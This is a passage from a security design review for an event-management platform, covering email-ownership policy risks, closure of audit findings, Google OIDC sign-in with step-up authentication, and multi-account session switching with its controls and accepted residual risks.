| Non-Admin Policy Visibility (`API-64`) | `GET /api/v1/me/email-ownership-policy` (`API-64`, `CurrentUser`, `Cache-Control: no-store`) exposes only the two effective booleans and omits admin actor/audit metadata; `UserView` keys remain unchanged. Voluntary ownership confirmation (`API-58/59`) stays available in all 4 combinations. | `docs/SYSTEM_DESIGN.md` §8.20 |
| Skipped Row Non-Replay & SMTP Boundary (`7.15`, `10.17`) | `email_notifications` rows marked `skipped` (`email_ownership_unproven`) are terminal and never auto-replayed if the policy is later toggled to `false`. Outstanding reset tokens are re-checked both pre-Argon2 and under `FOR UPDATE` in `reset_password` (toggling OFF -> ON immediately invalidates unredeemed tokens for unproven accounts). Once `recheck_and_render` + `revalidate` pass and SMTP I/O (`deliver_now`) starts, an already-dispatched message cannot be recalled. | `docs/SYSTEM_DESIGN.md` §7.15, §10.17 |

### 2. Explicit Security Tradeoffs & Residual Risks When Disabling Policies

1. **Disabling `require_email_ownership_for_password_reset` (`false`) — Account Takeover via Unproven Mailbox / Re-exposure of `SEC-18`:**
   - **Risk:** While `require_email_ownership_for_password_reset = false`, any party who controls the registered email address of an `active`, `email_verified_at IS NOT NULL` account can trigger `API-05` (`forgot-password`) and redeem `API-06` (`reset-password`) **even if mailbox ownership was never proven** (`admin_manual` accounts, or legacy accounts with `account_verification_method IS NULL` and `email_ownership_verified_at IS NULL`).
   - **Impact:**
     - If an admin manually verified an account (`API-57`) whose registered email address contains a typo, belongs to a third party, or was not independently verified as belonging to the user, the actual holder of that mailbox can take over the account via password reset.
     - Re-exposes `SEC-18` (registration squatting + preference/name retention) for legacy/manually verified accounts without ownership proof if an attacker squatted an address that later passes `admin_manual` verification without mailbox confirmation.
   - **Mitigation:** Setting defaults to `true` (safe fail-closed baseline), `/admin/settings` displays an explicit warning detailing this risk before toggling, changes are audited in `email_ownership_policy_audits`, and toggling back to `true` immediately blocks both pending queued reset jobs and outstanding unredeemed reset tokens under `FOR UPDATE`.
2. **Disabling `require_email_ownership_for_event_emails` (`false`) — Notification Delivery to Unproven Mailboxes:**
   - **Risk:** Event-published broadcasts (where opted in) and transactional attendee application emails are delivered to `active`, `email_verified_at IS NOT NULL` accounts even if `email_ownership_verified_at IS NULL`.
   - **Impact:** The holder of an unproven registered mailbox learns event registration/application status (still **no** `online_url`, `reason`, `review_note`, or credentials).
   - **Mitigation:** Defaults to `true`; `online_url` and private application notes remain excluded from all emails (`v1.4` controls); voluntary ownership proof (`API-58/59`) remains available.

---

## v1.11 (Wave 2 — Findings 6–14) Security & Gate Closure Delta Review (2026-11-18)

> *Scope (`v1.11`, Wave 2 atop `v1.9` Wave 1 & `v1.10`):* Closes `V26` (`R2`/`RR2` S3/MinIO object `etag` pinning & TOCTOU fence), `SEC-13` (CI 40-char SHA pinning & Trivy container scanning), `SEC-14` (`FRONTEND_ORIGIN` compose cleanup), and `V53`/`Q51` (unified append-only `admin_audit_logs`), records Phase 6 verification gate artifacts (`V11`, `V51`, `V27/V28/V35` under `docs/verification/`), and audits the security posture of Wave 2 features (`API-89..106`: Vietnamese trigram search, event cover banners & `SafeMarkdown`, two-step verified email change & self-service account deactivation, event cloning, OWASP CSV roster export & post-approval speaker revocation/revision, `/admin/health` `QueueMonitorPool` & `/admin/audit-logs`, codebase modularization, and Admin manual email dispatch & `[TEST]` test console).

### 1. Security Gate Closures (`V26`, `SEC-13`, `SEC-14`, `V53`, `V11`, `V51`, `V27/V28/V35`)

| Item | Previous Posture | Wave 2 (`v1.11`) Remediation & Security Guarantee |
|---|---|---|
| **`V26` (`R2` / `RR2`, `V29`)** — Post-`complete_upload` S3/MinIO overwrite within 600s PUT TTL | `Risk Acceptance Proposed` (no `etag` column or download-time `stat` check) | **Closed in code (`0` new API IDs; hardens `API-27`, `API-29`, `API-42`, and `v1.9` `API-75`):** Additive `speaker_submission_files.etag VARCHAR(128)` (`ck_speaker_submission_files_etag_nonempty`, `normalize_etag` rejecting empty/weak `W/`/control-char ETags). `complete_upload` (`API-27`, outside DB locks) brackets `read_magic_prefix` between `stat_before` and `stat_after` TOCTOU checks (`etag_before == etag_after` and `len_before == len_after`, rejecting mid-read overwrites with `409 file_integrity_mismatch` + `security_alert = "submission_file_toctou_overwrite"`), and persists `etag` on `pending -> active` promotion. Before minting any presigned GET URL (`API-29` owner, `API-42` Admin, `API-75` shared attendee slides), `verify_active_file_object_integrity` re-checks `stat_object` `content_length == file.size_bytes` and `etag == file.etag` (`409 file_integrity_mismatch` + `security_alert = "submission_file_integrity_mismatch"` with zero URL minted on mismatch). Legacy `etag IS NULL` rows still enforce `size_bytes` and backfill `etag` opportunistically after `upload_expires_at` and via `submission_file_cleanup` (`mode:audit` audits all active objects in keyset batches). |
| **`SEC-13`** — Mutable GitHub Action tags & missing container vulnerability scan | Open LOW backlog | **Closed in repo:** All third-party `uses:` actions in `.github/workflows/ci.yaml` and `.github/workflows/deploy.yml` are pinned to verified 40-character lowercase hex commit SHAs with `# vX.Y.Z` comments (`dtolnay/rust-toolchain` pinned to `refs/heads/master` SHA with `toolchain: "1.95.0"`), explicit `permissions: contents: read`, `persist-credentials: false`, pinned `cargo-audit`/`cargo-deny` tool versions, `npm ci --ignore-scripts`, `.github/dependabot.yml` (`github-actions`), and a blocking post-incident `aquasecurity/trivy-action` (`v0.35.0+` SHA, `CRITICAL,HIGH`, `exit-code: "1"`, `.trivyignore.yaml`) job gating `deploy.yml`. |
| **`SEC-14` hygiene** — Unused `FRONTEND_ORIGIN` in Compose/env files | Open operational hygiene note | **Closed in repo:** Obsolete `FRONTEND_ORIGIN` declarations removed from `deploy/docker-compose.prod.yml`, `deploy/.env.prod.example`, and `.env.example` (API CORS remains disabled and boot-enforced off per `ADR-024`); enforced by static assertions in `tests/queue/db_roles.rs`. |
| **`V53` (`Q51`)** — Unified DB audit trail for Admin mutations | Open Non-blocking / Condition-dependent | **Closed in code (`API-102`):** Append-only `admin_audit_logs` (`REVOKE UPDATE, DELETE ON admin_audit_logs FROM app_runtime;` in `deploy/postgres/harden.sql`, verified in `tests/queue/db_roles.rs`) records strongly typed `AuditAction` / `AuditTargetType` / `AuditPayload` rows (with `before_save` recursive PII/secret key denylist) **inside the exact same `DatabaseTransaction`** across `admin_users` (`change_role`, `suspend`, `reactivate`, `verify_account`), `events` (`publish`, `cancel`, `delete`), `waitlist` (`promote`, `promote_next`), and `email_ownership_policies` (`update_admin_settings`), exposed via `RequireAdmin` `GET /api/v1/admin/audit-logs` (`Cache-Control: no-store`). |
| **`V11`, `V51`, `V27/V28/V35`** — Phase 6 verification artifacts | Partially verified locally; live staging/Compose transcripts & sign-off pending | Rehearsal harnesses (`deploy/rehearsals/rehearse_v51_live_compose_maintenance.sh`, `verify_storage_v27_v28_v35.sh`) and truth-aligned artifacts/disposition matrices updated in `docs/verification/` (`V27_V28_V35.md`, `V51.md`, `V11.md`) alongside `deploy/smoke.sh` Check 12; live AWS S3 staging & live multi-container Compose execution remain pending until run on target infrastructure. |

### 2. Security Controls Across Wave 2 Feature Additions (`Findings 6–11, 13–14`)

| Area | Threat Mitigated | Controls Enforced |
|---|---|---|
| **Vietnamese & Cross-Program Search (`Finding 6`)** | Unapproved proposal probing (`API-14`), `online_url` substring oracle, combining-mark `%%` DoS, superuser DDL requirement | Uses PostgreSQL 17's trusted `pg_trgm` extension (`NOSUPERUSER` `app_owner` safe) + pure SQL `IMMUTABLE PARALLEL SAFE STRICT` `public.f_vn_fold(text)` (`GRANT EXECUTE ... TO app_runtime` in migration & `harden.sql`). Rust `parse_vn_search_patterns` folds and validates `2..=100` folded base chars **before** escaping `\`, `%`, `_` (`ESCAPE chr(92)`), rejecting combining-mark-only inputs (`400`/`422`). Public/Admin event search `EXISTS` subquery requires `ep.participation_type = 'speaker' AND ep.status = 'approved'` and searches only `events.title`, `events.venue_name`, `topic_title`, `tags`, and approved speaker `users.name` — **never** unapproved/revoked proposals or `events.online_url`. |
| **Event Cover Banners & `SafeMarkdown` (`Finding 7`, `API-89..91`)** | Image decompression bombs, polyglot/animated uploads, EXIF leaks, draft asset disclosure, stored XSS / CSP violations | Reuses `avatar_codec`'s shared `decode_semaphore` + `ImageDecodeSpec` (`JPEG`/`PNG`/`WebP` static single-frame `<= 5 MiB`, post-orientation `320x180..=4096x4096`, `<= 16,777,216` pixels, `moxcms` ICC->sRGB, EXIF stripped, lossless WebP `<= 1280x720`), route-scoped `5,308,416`-byte body cap on `PUT /api/v1/admin/events/{id}/banner` only, `If-Match: "banner-<N>"` + `Upload-Attempt-ID` fencing, `REVOKE DELETE ON event_banners FROM app_runtime`, and `ON DELETE SET NULL` + `event_pid` draft-delete retirement (`event_banner_cleanup`). `API-91` gates `draft` banners strictly to active Admins (`OptionalUser`, `private, no-store`, `404` for guests/non-admins) while serving non-draft banners same-origin (`img-src 'self' blob:` unchanged). `SafeMarkdown` parses to pure React JSX (**zero** `dangerouslySetInnerHTML`, raw HTML escaped, `https:`/`mailto:` URL allowlist with `rel="noopener noreferrer"`, **zero** `<img>` tags, **zero** inline `style`). |
| **Verified Email Change & Account Deactivation (`Finding 8`, `API-92..95`)** | Password oracle (`SEC-02`), mail body injection (`SEC-03`), victim-click confused-deputy email takeover, session persistence, `V52` last-admin lockout, orphaned seats | `API-92` & `API-95` verify `current_password` via Argon2id **outside** DB locks (`argon2_semaphore` + `record_failed_login` lockout + Nginx `zone=auth` + 60s per-account cooldown on `API-92`). `AuthEmailWorker` (`EmailChangeConfirm` to `pending_email`, token-free `EmailChangeNotice` to current `email`) keeps queue payloads secret-free and templates omit `name`/`pending_email` (`SEC-03`). `API-93` requires `CurrentUser` (`actor.id` + `email_change_request_tv == actor_tv`), stamps both `email_verified_at` and `email_ownership_verified_at` (`method = 'email_link'`), appends `account_verification_audits` (`source = 'email_change'`), clears reset/verification tokens, and rotates `token_version + 1`; password change/reset/logout-all/suspend immediately invalidate any pending email change. `API-95` enforces `V52` (`409 cannot_deactivate_last_admin`), cancels/withdraws upcoming participations in canonical lock order (triggering `auto_fifo` waitlist promotion cleanly), disables preferences, retires avatars, bumps `token_version + 1`, and sets terminal `status = 'deactivated'` (`403 account_deactivated`). |
| **One-Click Event Cloning (`Finding 9`, `API-96`)** | Unauthorized draft probing, `40P01` deadlocks, accidental PII/participation/outbox duplication | Runs under `events FOR UPDATE -> users FOR SHARE` (`lock_and_guard`, `404`/`403` evaluated before `400` payload validation), truncates default titles on Unicode scalar boundaries (`<= 200` chars), clamps shifted deadlines within `ck_events_deadlines`, and inserts a single clean `draft` row (`registered_count = 0`, `general_registered_count = 0`, `extra_registered_count = 0`, `allocated_extra_count = 0`, `approved_speaker_count = 0`) with **zero** copied participations, tickets, banners, or outbox rows. |
| **CSV Roster Export & Speaker Controls (`Finding 10`, `API-97..100`)** | OWASP CSV Formula Injection on Admin workstations, unauthenticated link leaks, co-Admin self-review, post-revocation door admission | `API-97` (`RequireAdmin`, `Cache-Control: no-store`, `X-Content-Type-Options: nosniff`, downloaded via Bearer `Blob`) prefixes `'` before RFC 4180 quoting on any cell starting with `=`, `+`, `-`, `@`, `\t`, or `\r` (raw or after stripping leading whitespace, control chars, and zero-width format chars), strips `\0`, normalizes embedded CR/LF to `' '`, and omits `online_url`, `reason`, `review_note`, and `notes_to_admin`. `API-98` (`revoke`) and `API-99` (`request-changes`) enforce `can_review_submission` (`403` on self-action), decrement `approved_speaker_count - 1` and invalidate live `event_tickets` eligibility on `approved -> revoked` (even if the speaker was suspended), keep `revision_requested` inside `uq_event_participations_active`, and omit `review_note` from emails. `API-100` (`resubmit`) enforces `BL-06` owner-only `404`. |
| **System Health UI & Service Modularization (`Findings 11 & 13`, `API-101`)** | `app_runtime` -> `loco_queue` privilege creep (`V42`), lock-order regressions during refactoring | `API-101` (`RequireAdmin`, `Cache-Control: no-store`) reads `loco_queue.pg_loco_queue` strictly through bounded 1-connection `QueueMonitorPool` (`app_queue` via `QUEUE_URL`), keeping `app_runtime` denied on `loco_queue`. Finding 13 splits monolithic services/pages behind re-exporting `mod.rs` façades while preserving 100% of global lock ordering (`§5.6`/`§5.13.2`), outside-TX storage/SMTP I/O, and authorization policies. |
| **Admin Manual Email Dispatch & Test Console (`Finding 14`, `API-103..106`)** | Raw auth token disclosure, open SMTP relay abuse, counterfactual notification spoofing, `online_url` leaks, CSP inline-style violations | Operational auth dispatches (`API-105`) never return or log raw tokens (only bumping generation + enqueueing `AuthEmailWorker`); `[TEST]` test sends (`API-104`) use `"TEST-PREVIEW-TOKEN-DO-NOT-USE"`, restrict `to_email` in production (`test_allow_any_recipient: false` -> `403 test_recipient_restricted` unless target is an active Admin), and enforce per-Admin window rate limits (`429` + `Retry-After`) + global SMTP `RateLimiter`. Operational sends (`API-105`, `API-106`) synchronously enforce live DB status preconditions, `v1.6` email ownership policies, and `event_published` marketing opt-in (`409`), never include `online_url`, mint a fresh `Message-ID` only when re-sending a prior `sent` row, and render UI previews strictly in `<pre>`/`<code>` blocks (`style-src 'self'` safe). |

---

## Google OIDC Authentication, Passwordless Accounts & Unified Step-Up Delta Review

> *Scope:* Introduces optional Google Sign-In via OAuth 2.0 / OIDC Authorization Code Flow with PKCE `S256`, passwordless account support (`users.password` nullable, `has_password: bool`), explicit identity linking/unlinking, unified step-up re-authentication across sensitive endpoints, and public Legal pages (`/privacy`, `/terms`).

| Threat / Boundary | Security Guarantee | Verification Target |
|---|---|---|
| **Authorization Request & CSRF / Mix-up / Replay (RFC 9700)** | Pre-auth & authenticated CSRF required on `/start` (`Origin`/`Referer` + HMAC CSRF header); 256-bit CSPRNG `state` + independent HttpOnly `eh_oauth_bind` browser binding cookie (hashed with SHA-256 at rest in `oauth_transactions`); PKCE `S256` exclusively (verifier AES-256-GCM encrypted at rest via domain-separated `GOOGLE_OAUTH_STATE_ENCRYPTION_KEY`); single-use atomic `UPDATE ... WHERE consumed_at IS NULL` prevents replay & concurrent races. Redirect destinations are path-allowlisted (`validate_safe_redirect_path`). | `src/services/oidc.rs`, `src/controllers/oauth.rs`, `tests/requests/google_oidc.rs` |
| **ID Token Cryptographic & Claim Verification (OIDC Core 1.0)** | Minimal scopes (`openid email` / `profile`, no offline refresh tokens, zero upstream Google tokens persisted); confidential client auth; discovery + JWKS cached per issuer/jwks URI with automatic unknown-`kid` single-flight refresh; `jsonwebtoken` (`aws_lc_rs` RS256) strictly checks signature, `iss` allowlist (`https://accounts.google.com` or `accounts.google.com`), `aud` + required `azp` for multi-audience tokens, `exp`/`nbf` clock-skew bounds, OIDC `nonce` SHA-256 match, and `email_verified = true`. | `src/services/oidc.rs`, `tests/support/mock_oidc.rs`, `tests/requests/google_oidc.rs` |
| **Pre-Hijacking, Identity Binding & Email Ownership** | Identities bind strictly to `(provider, issuer, sub)` (`user_oauth_identities`), never email. Already-verified local accounts reject unauthenticated Google auto-merge (`oauth_error=link_required`). Unverified local registrations matching a verified Google email are reclaimed cleanly (`password = NULL`, `token_version + 1`, verification token scrubbed). Authoritative `email_ownership_verified_at` (`google_oauth`) is granted ONLY for consumer `@gmail.com`/`@googlemail.com` or Workspace accounts whose verified `hd` domain matches the email domain; third-party domains remain ownership-unproven. | `src/services/oidc.rs`, `src/settings/oauth.rs`, `tests/requests/google_oidc.rs` |
| **Passwordless Accounts & Lockout/Timing Defenses** | `users.password` is NULL for passwordless accounts (never empty string or dummy hash; enforced by `ck_users_password_nonempty`). Password login runs `dummy_verify` on missing password and exits `401 invalid_credentials` without incrementing `failed_login_attempts` (blocking lockout DoS); password-reset ignores accounts without local password. | `src/services/identity.rs`, `migration/src/m20262101_000001_google_oidc_and_identity.rs` |
| **Google OAuth + TOTP MFA Continuation** | Google callback for MFA-enabled accounts never mints an `eh_session`; redirects to `/login?mfa=pending` with HttpOnly `eh_mfa_pending` challenge cookie hashed + bound (`mfa_challenge_binding_hash`, `mfa_challenge_token_version`, `mfa_challenge_oauth_identity_id`) and verified via `POST /api/v1/auth/login/mfa`, creating sessions labeled `google_oauth_mfa`. | `src/services/oidc.rs`, `src/services/totp_mfa.rs`, `tests/requests/google_oidc.rs` |
| **Unified Step-Up & Last-Credential Protection** | Sensitive operations (`email_ownership_request`, `email_change_request`, `account_deactivate`, `totp_setup`, `totp_disable`, `passkey_register`, `passkey_delete`, `data_export`, `oauth_link`, `oauth_unlink`, `password_set`, `password_remove`) accept inline password or single-use `user_step_up_proofs` bound to `(user_id, session_id, token_version, action, resource_hash)` via `X-Step-Up-Token`, body `step_up_token`, or HttpOnly `eh_step_up` cookie. Passkey step-up requires `allowCredentials` + WebAuthn User Verification (`UV = true`); Google step-up requires `prompt=login&max_age=0` + matching linked `sub` + fresh `auth_time`. Removing password/passkey/Google locks `users FOR UPDATE` and atomically blocks removing the last usable login factor (`409 last_credential_protected`). Security emails dispatch via `SecurityAlertWorker`. | `src/services/step_up.rs`, `src/services/webauthn.rs`, `src/services/identity.rs`, `tests/requests/google_oidc.rs` |
| **Feature-Flag Fail-Closed & Least Privilege** | `settings.google_oauth.enabled` defaults `false`; production boot rejects non-HTTPS redirect/issuer/discovery/JWKS URLs or test secret placeholders. `deploy/postgres/harden.sql` & `tests/queue/db_roles.rs` validate `app_runtime` DML isolation and `app_owner` ownership across `user_oauth_identities`, `oauth_transactions`, and `user_step_up_proofs`. | `src/settings/{oauth,production_guard}.rs`, `tests/migration/tc_mig_google_oidc.rs`, `tests/queue/db_roles.rs` |

## Multi-account Switch, level B (ADR-056) Security Delta Review (2026-12)

Up to 5 accounts can be signed in on one browser profile, with switching, re-authentication of
admins and event staff at step-up strength, and unsynced offline check-ins bound to the account
that scanned them. The design is the server-side session-group model of ADR-056 (threat model
revision 3 with amendments A1-A15). Behind `multi_account_enabled` (default off).

### 1. Controls

| Area | Control | Evidence |
|---|---|---|
| **Credentials unchanged** | `__Host-eh_session` stays the only credential for normal requests and always holds the active member's session. The new `__Host-eh_session_group` cookie (HttpOnly, Secure, `SameSite=Lax`, `Path=/`, 256-bit random, stored only as SHA-256) is read only by group operations, bootstrap and login placement. `CurrentUser`, `RequireAdmin`, the CSRF layer and the controllers are unchanged. Production boot rejects a group cookie name without `__Host-`. | `src/services/cookies.rs`, `src/settings/{auth_session,production_guard}.rs`, `tests/requests/multi_account.rs` |
| **Group token never cleared on doubt** | A missing, unknown, expired or duplicate group token is "no group" for reads and answers 409 `account_group_changed` when the request's session belongs to a live group. Only a response that verified the token under `FOR UPDATE` and deleted the group clears the cookie (`DeletedGroup` is the only way to build the clear). Recovery is an explicit Regroup (protected CSRF, `CurrentUser`). | `src/models/account_session_groups.rs`, `src/services/account_sessions.rs` |
| **Tab identity binding** | Every SPA request carries `X-Account-Context: <user pid | anonymous>` (SSE: `?account_context=`). The session guard answers 409 `account_context_mismatch` (`reason` `identity_changed`, `signed_in`, `signed_out`; the body never names the cookie's account) before any handler; the header is a precondition only and never selects an identity. Header-less requests get the `X-Account-Resolved` echo. Mutations are never re-sent across an identity change; a tab that rendered one user reloads before it renders another. | `src/middleware/auth_security.rs`, `frontend/src/lib/requestIdentity.ts`, `tests/requests/account_context_guard.rs`, `frontend/e2e/multi-account.spec.ts` (MA-T3-10, 11, 14, 15, 17) |
| **Privileged accounts** | Admins and users with an active event staff assignment are privileged, evaluated fresh at every switch and re-auth. Switch never enters a privileged, expired, revoked, locked or unavailable member (403 `account_reauth_required` / `account_unavailable`); re-entry is a normal login with `reauth_account_id` at step-up strength: password (+TOTP when enabled), passkey with UV, Google with a fresh `auth_time` (`prompt=login`, `max_age=0`). Switching away from a privileged account revokes its session (`privileged_switched_away`). Joining an existing privileged member below step-up strength rolls the whole login back (409 `account_reauth_required`, A4). | `src/services/account_sessions.rs`, `src/services/{webauthn,oidc}.rs`, MA-T5-* |
| **Atomicity and lock order** | One lock order (users, flag row, groups, members, sessions); group row `FOR UPDATE` with a token re-check for every mutation authorized by the group token; uniqueness of slot, user and session in the database (5 accounts max, INV-4) mapped to 409; self-rotating flows (password change, email change, TOTP enable/disable, Google unlink, password set/remove) repoint the calling member under its lock. | `tests/services/account_switch_concurrency.rs` |
| **CSRF** | Switch, Remove and Sign out of all accounts on this browser are PRE_AUTH paths (either token scope plus a trusted `Origin`/`Referer`); Regroup is protected (`a.*` only). All are POST. | `src/middleware/auth_security.rs` |
| **Kiosk** | A kiosk-locked session cannot list, add, switch, remove, regroup or discard (403 `kiosk_session_locked`); a session cannot be locked while its group has another member (409 `kiosk_requires_single_account`). | `tests/requests/admin_kiosk.rs`, MA-T12-* |
| **Offline check-ins (user requirements R1-R10)** | Pending check-ins are encrypted per owner (non-extractable AES-GCM-256 keys, AAD binds owner, event, entry and deadline) in IndexedDB `eventhub-offline-check-in-v2`, hold no attendee name, email or participation type, and leave the device only through a sync answer, the owner's counted double-confirmed discard (`POST /api/v1/me/offline-check-ins/discards`, audited `check_in.offline_discarded`), or the sync deadline (24 h after the event, server-confirmed time, A3). Sync runs only through a currently valid session of the original scanner with today's authorization checks; `checked_in_by` is the scanner, `synced_at` the sync time. Rosters stay session-bound and are purged as soon as the session is known to be invalid. | `frontend/src/lib/offlineCheckInStore.ts`, `src/services/offline_check_ins.rs`, `tests/requests/offline_check_ins.rs`, MA-T13-* |
| **Audit, logs, metrics** | `account_session_audit_logs` (append-only for `app_runtime`, `REVOKE UPDATE` in `harden.sql`, purged after `account_audit_retention_days` = 90) records login, add, re-auth, switch, remove, the three logouts and group dissolution, including denials; IPs are stored as a blinded 32-hex hash. No raw session, group, CSRF, step-up or OAuth value, password, TOTP or recovery code is logged (leakage suite). Metrics `event_platform_auth_account_ops_total` and `event_platform_auth_account_context_mismatch_total` carry closed label sets. | `src/models/account_session_audit_logs.rs`, `tests/security/multi_account_leakage.rs` |
| **Rate limits** | New scopes `account_switch` and `account_group_mutation` (30/min, burst 10, keyed by the group) next to the existing `auth_ip`. | `src/services/http_rate_limit.rs`, `config/*.yaml` |
| **Flag enforcement** | Every operation reads `multi_account_enabled` in its transaction (403 `multi_account_disabled`); turning it off freezes groups and dissolves each at that browser's next sign-in or sign-out. | MA-T14-* |
| **No secrets in web storage** | The account list lives only in memory; `localStorage`, `sessionStorage`, both IndexedDB databases and `document.cookie` hold no session or group token and no account list. | MA-T11-05 (Playwright) |

### 2. Denied cases (all covered by tests named after the threat-model IDs)

- Forged or replayed group tokens, tokens of another browser, and tokens superseded by a rotation: 401 `account_group_invalid` or 409 `account_group_changed`; nothing changes.
- Switch to an account that is not a member of the presented group: 404 `account_not_found` (no existence oracle across groups).
- Re-auth as a different user than the member: 409 `reauth_account_mismatch` (Google: redirect with that code); no session, member unchanged.
- A sixth account: 409 `account_limit_reached {limit: 5}`; the login transaction is rolled back (a consumed TOTP step too).
- Requests whose declared context differs from the cookie's identity, including a stale tab's sign-out: 409 `account_context_mismatch` (or 403 `csrf_invalid` when the CSRF token belongs to the previous session); no local state of another account is cleared.
- Sync or discard of another owner's records (header A, cookie B): 409; nothing recorded or deleted. Discard by an account without any staff assignment for the event: 403, no audit row.
- Unknown fields, malformed JSON and invalid UUIDs: 400 `invalid_request` or 400 `validation_failed`; no endpoint answers 422.

### 3. Accepted residual risks

1. A stolen group token reaches the ordinary members of that browser until rotation, logout or expiry (same class as session cookie theft).
2. XSS on our origin can switch between and act as every ordinary member of the browser, not only the active account; privileged members still need re-authentication, and the strict CSP remains the primary control.
3. A holder of a stolen member session can run Regroup and sign the browser's other members out; it cannot reach them.
4. Pre-deploy SPA bundles send no context header until reloaded; enabling the flag a day after the deploy keeps that window away from real switches.
5. Header-less subresource and download GETs to `/api/v1` are not bound to an account context.
6. Adding a privileged account that is not yet in the list, and "sign out of all accounts, then sign in", use login strength (as today).
7. In-flight requests of a privileged account fail with 401 once the browser switched away from it.
8. A lost addition response leaves the other members unreachable until Regroup or expiry.
9. With the flag off, unreachable member sessions stay valid until expiry or the browser's next sign-in or sign-out.
10. Pending check-ins (no attendee names) can stay encrypted on the device after their scanner's session ended, until synced, discarded or 24 h after the event; XSS or devtools access to the unlocked profile can decrypt them meanwhile (approved by the user).
11. During the deploy window, pre-update tabs still wipe the v1 offline database on a 401 or the legacy `logout` message; v1 entries recorded under a stale identity keep the previous release's attribution. Deploy outside check-in windows.
12. An attacker-triggered lockout blocks instant switching into the victim's member until it ends.
13. A revocation that happens while the device is offline is learned only on reconnect or at the local session deadline; until then the roster stays usable offline.
14. Browser storage eviction or clearing site data deletes pending records (`navigator.storage.persist()` lowers the risk).
15. A scanner whose session ended involuntarily learns about waiting records only after signing in again on that device.
16. Offline, pending records past their local deadline stay (hidden from sync) until a server response confirms the time (A3).
17. A privileged session left behind by Add Account stays valid but unreachable from this browser until it expires or its member re-authenticates (A5).
18. A stale tab that was scanning offline when another tab switched away from its (privileged) account can no longer verify codes, because the switch purged that account's attendee list; the scan is refused, never stored under the new account (observed in `frontend/e2e/multi-account.spec.ts` MA-T13-09).
